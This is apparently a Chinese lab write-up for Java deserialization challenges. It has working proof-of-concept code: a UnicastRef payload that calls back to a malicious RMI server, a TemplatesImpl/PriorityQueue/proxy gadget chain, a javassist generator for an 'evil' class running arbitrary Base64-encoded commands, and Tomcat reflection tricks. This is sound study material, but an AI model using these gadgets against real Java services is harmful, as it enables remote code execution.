（很奇怪虽然报错了，但是计算器还是弹了出来）

看一下要怎么避免这种情况

网络上[一篇文章](https://xz.aliyun.com/news/7527?time__1311=Yqfxg7DQG=oeqGXenxUxiucgnmP8hbD&u_atoken=62dbdfbc0a431d9d61a72de56ca01c43&u_asig=0a47314717441141571495387e010e#toc-1)如下写道：

![image-20250408212026144](./images/48.webp)

文中提到了UnicaseRef对象不用封装成Remote类型便可以直接拿来用

芜湖，改一手

```java
package org.example;

import com.yxxx.javasec.deserialize.MyObjectInputStream;
import com.yxxx.javasec.deserialize.Utils;
import sun.rmi.server.UnicastRef;
import sun.rmi.transport.LiveRef;
import sun.rmi.transport.tcp.TCPEndpoint;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.rmi.server.ObjID;
import java.util.Random;

public class Main {
    public static void main(String[] args) throws Exception {
        ObjID id = new ObjID(new Random().nextInt()); // RMI registry
        TCPEndpoint te = new TCPEndpoint("127.0.0.1", 1099);
        UnicastRef ref = new UnicastRef(new LiveRef(id, te, false));
        ByteArrayOutputStream bytes = new ByteArrayOutputStream();
        ObjectOutputStream out = new ObjectOutputStream(bytes);
        out.writeUTF("SJTU");
        out.writeInt(1896);
        out.writeObject(ref);
        System.out.println(Utils.bytesTohexString(bytes.toByteArray()));
        ByteArrayInputStream byteArrayInputStream = new ByteArrayInputStream(bytes.toByteArray());
        ObjectInputStream objectInputStream = new MyObjectInputStream(byteArrayInputStream);
        objectInputStream.readUTF();
        objectInputStream.readInt();
        objectInputStream.readObject();
    }
}
```

本地测试成功弹出计算器，拿着打印出来的hex字符串去测试一下，也成功弹出

剩下就是只要把恶意服务端那边的命令换一下就可以了

# Lab7

参考文章：<https://blog.hackpax.top/JavaDeserializeLabs/#0x07-Lab7>

# Lab9

题目给了个MyInvocationHandler，主要内容就是反射调用type参数的所有方法

![image-20250415162523129](./images/49.webp)

一下子就想到了可以利用TemplatesImpl里面的newTransformer()方法，来实现任意类加载

然后又是在invocationhandler里面的，那肯定就是要利用动态代理来解决题目

动态代理的工作原理大家肯定都清楚，在这里的话需要调用任意的**有参**方法，不然的话`xmethod.invoke(args[0]);`会报错

在cc链中有利用到动态代理和newTransformer()方法的是cc2这条链

可惜题目依赖里面没有cc了

但是无妨，PriorityQueue类还是可以用的，并且PriorityQueue的shiftDownUsingComparator()方法中存在一个compare()方法的调用

![image-20250415163212550](./images/50.webp)

comparator如果为代理对象，根据前面的动态代理的知识，对应的invocationHandler中的invoke()方法就会被调用，因此这里的comparator需要是一个invocationHandler为MyInvocationHandler对象的动态代理

当调用到compare()方法后，就会触发invoke()，compare()的参数，即queue数组中的元素会传入invoke()的args

因此poc如下：

```java
package org.example;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import com.yxxx.javasec.deserialize.MyInvocationHandler;
import com.yxxx.javasec.deserialize.Utils;

import javax.xml.transform.Templates;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Comparator;
import java.util.PriorityQueue;

public class Main {
    public static void main(String[] args) throws Exception{
        TemplatesImpl templates = new TemplatesImpl();
        Class tc = templates.getClass();
        Field nameField = tc.getDeclaredField("_name");
        nameField.setAccessible(true);
        nameField.set(templates, "aaa");
        Field bytecodesField = tc.getDeclaredField("_bytecodes");
        bytecodesField.setAccessible(true);
        byte[] code = Files.readAllBytes(Paths.get("E:\\mycode\\tmp\\Test.class"));
        byte[][] codes = {code};
        bytecodesField.set(templates, codes);
        Field tfactoryField = tc.getDeclaredField("_tfactory");
        tfactoryField.setAccessible(true);
        tfactoryField.set(templates, new TransformerFactoryImpl());
//        templates.newTransformer();

        InvocationHandler myinvocationhandler = new MyInvocationHandler();
        Field typeFiled = MyInvocationHandler.class.getDeclaredField("type");
        typeFiled.setAccessible(true);
        typeFiled.set(myinvocationhandler, Templates.class);

        Comparator comparator = (Comparator) Proxy.newProxyInstance(Comparator.class.getClassLoader(), new Class[]{Comparator.class}, myinvocationhandler);
        PriorityQueue priorityQueue = new PriorityQueue<>(comparator);
        Class pc = PriorityQueue.class;
        Field sizeField = pc.getDeclaredField("size");
        sizeField.setAccessible(true);
        sizeField.set(priorityQueue, 2);
        Field queueField = pc.getDeclaredField("queue");
        queueField.setAccessible(true);
        queueField.set(priorityQueue, new Object[]{templates,templates});

        ByteArrayOutputStream bytes = new ByteArrayOutputStream();
        ObjectOutputStream out = new ObjectOutputStream(bytes);
        out.writeUTF("SJTU");
        out.writeInt(1896);
        out.writeObject(priorityQueue);
        System.out.println(Utils.bytesTohexString(bytes.toByteArray()));
        ByteArrayInputStream byteArrayInputStream = new ByteArrayInputStream(bytes.toByteArray());
        ObjectInputStream objectInputStream = new ObjectInputStream(byteArrayInputStream);
        objectInputStream.readUTF();
        objectInputStream.readInt();
        objectInputStream.readObject();
    }
}
```

成功弹出计算器

如果说给invocationHandler赋值的时候，type如果是TemplatesImpl.class，那么会报错，methods数组值也有很多

所以这里我们应该是给type赋值Templates.class才对，这样子methods数组里面就只有两个方法了

# javassist的妙用

javassist可以动态生成java字节码，可以在程序运行时生成新的类

导入依赖

```xml
<dependency>
    <groupId>org.javassist</groupId>
    <artifactId>javassist</artifactId>
    <version>3.30.2-GA</version>
</dependency>
```

更具体的描述可以在：[https://cina666.github.io/2025/03/21/java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E4%B9%8BRome/找到，这里就简单总结一下](https://cina666.github.io/2025/03/21/java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E4%B9%8BRome/%E6%89%BE%E5%88%B0%EF%BC%8C%E8%BF%99%E9%87%8C%E5%B0%B1%E7%AE%80%E5%8D%95%E6%80%BB%E7%BB%93%E4%B8%80%E4%B8%8B)

## 创建恶意类

```java
public static byte[] getEvilBytes(String cmd) throws Exception {

    ClassPool classPool = ClassPool.getDefault();
    CtClass ctClass = classPool.makeClass("evil");
    // 设置父类为 AbstractTranslet
    CtClass abstractTransletClass = classPool.get(AbstractTranslet.class.getName());
    ctClass.setSuperclass(abstractTransletClass);
    // 编写恶意代码
    String code = "{"
            + " namesArray = new String[]{\"hello\"};"  // 初始化 namesArray
            + " java.lang.Runtime.getRuntime().exec(new String(java.util.Base64.getDecoder().decode(\"" + cmd + "\")));"  // 执行命令
            + "}";
    // 创建构造器
    CtConstructor constructor = new CtConstructor(new CtClass[]{}, ctClass);
    constructor.setBody("{ super(); " + code + " }");  // 调用父类构造器，并初始化字段
    ctClass.addConstructor(constructor);
    // 写入字节码到文件
    ctClass.writeFile();
    // 返回字节码
    return ctClass.toBytecode();
}
```

更详细的常见类代码：

```java
ClassPool classPool = ClassPool.getDefault();
CtClass ctClass = classPool.makeClass("evil");
String code = "{java.lang.Runtime.getRuntime().exec(\"calc\");}";
ctClass.setSuperclass(classPool.get(AbstractTranslet.class.getName()));//设置父类

CtConstructor constructor = ctClass.makeClassInitializer();//定义类初始化
constructor.setBody("System.out.println(\"静态代码块内\");");
constructor.insertBefore(code);//写静态代码块

CtField ctField = new CtField(CtClass.intType,"number",ctClass);//设置属性
ctField.setModifiers(Modifier.PUBLIC);//设置属性的修饰符
ctClass.addField(ctField);

CtField ctField1 = new CtField(classPool.get(String.class.getName()),"str",ctClass);
ctField1.setModifiers(Modifier.PRIVATE);
ctClass.addField(ctField1);

CtField ctField2 = CtField.make("public int qwq;",ctClass);//另一种构造属性的方法，更方便
ctClass.addField(ctField2);

CtConstructor constructor1 = new CtConstructor(new CtClass[]{classPool.get(String.class.getName()),classPool.get(int.class.getName())},ctClass);
constructor1.setBody("{this.str = $1;\nthis.number = $2;\nSystem.out.println(\"构造函数内\");}");
ctClass.addConstructor(constructor1);

CtMethod ctMethod = CtMethod.make("public int test(){return this.number;}",ctClass);
ctMethod.setModifiers(Modifier.PRIVATE);
ctClass.addMethod(ctMethod);

ctClass.writeFile();
```

会生成一个类文件

![image-20250416202625780](./images/51.webp)

## 修改类

```java
        ClassPool classPool = ClassPool.getDefault();
//        CtClass ctClass = classPool.makeClass("evil");
        CtClass ctClass = classPool.get("org.example.MyInvocationHandlerTest");
        String code = "{java.lang.Runtime.getRuntime().exec(\"calc\");}";
        ctClass.setSuperclass(classPool.get(AbstractTranslet.class.getName()));//设置父类

        CtConstructor constructor = ctClass.makeClassInitializer();//定义类初始化
        constructor.insertBefore(code);//写静态代码块

        ctClass.writeFile("MyInvocationHandlerTestOutPut");
```

# 绕过构造函数创建一个对象

## 通过ReflectionFactory

<https://www.cnblogs.com/strongmore/p/15470175.html>

这里写个方法方便之后进行调用

```java
public static Object createObjWithoutConstructor(Class clazz) throws Exception{
    ReflectionFactory reflectionFactory = ReflectionFactory.getReflectionFactory();
    Constructor<Object> constructor = Object.class.getDeclaredConstructor();
    Constructor<?> constructor1 = reflectionFactory.newConstructorForSerialization(clazz,constructor);
    constructor1.setAccessible(true);
    return constructor1.newInstance();
}
```

## 通过Unsafe

在高版本中sun包里面的类用不了可以通过反射来进行调用

那里面的类都是存在的，但是JDK做了限制不让用而已

这里写的是反射调用Unsafe，当然ReflectionFactory也是可以的

```java
public static <T> T createObjWithoutConstructor(Class<T> c) throws Exception{
    Class<?> name = Class.forName("sun.misc.Unsafe");
    Field unsafeField = name.getDeclaredField("theUnsafe");
    unsafeField.setAccessible(true);
    Method allocateInstanceMethod = name.getDeclaredMethod("allocateInstance", Class.class);
    allocateInstanceMethod.setAccessible(true);

    return (T) allocateInstanceMethod.invoke(unsafeField.get(null),c);
}
```

# 反射修改static final

<https://blog.csdn.net/qq_37687594/article/details/121317703>

例子如下：

```java
//反射获取所需属性
Field WRAP_SAME_OBJECT_FIELD = Class.forName("org.apache.catalina.core.ApplicationDispatcher").getDeclaredField("WRAP_SAME_OBJECT");
Field lastServicedRequestField = ApplicationFilterChain.class.getDeclaredField("lastServicedRequest");
Field lastServicedResponseField = ApplicationFilterChain.class.getDeclaredField("lastServicedResponse");

//使用modifiersField反射修改final型变量
java.lang.reflect.Field modifiersField = Field.class.getDeclaredField("modifiers");
modifiersField.setAccessible(true);
modifiersField.setInt(WRAP_SAME_OBJECT_FIELD, WRAP_SAME_OBJECT_FIELD.getModifiers() & ~Modifier.FINAL);
modifiersField.setInt(lastServicedRequestField, lastServicedRequestField.getModifiers() & ~Modifier.FINAL);
modifiersField.setInt(lastServicedResponseField, lastServicedResponseField.getModifiers() & ~Modifier.FINAL);
WRAP_SAME_OBJECT_FIELD.setAccessible(true);
lastServicedRequestField.setAccessible(true);
lastServicedResponseField.setAccessible(true);

//将变量WRAP_SAME_OBJECT_FIELD设置为true
if (!WRAP_SAME_OBJECT_FIELD.getBoolean(null)){
    WRAP_SAME_OBJECT_FIELD.setBoolean(null,true);
}
```
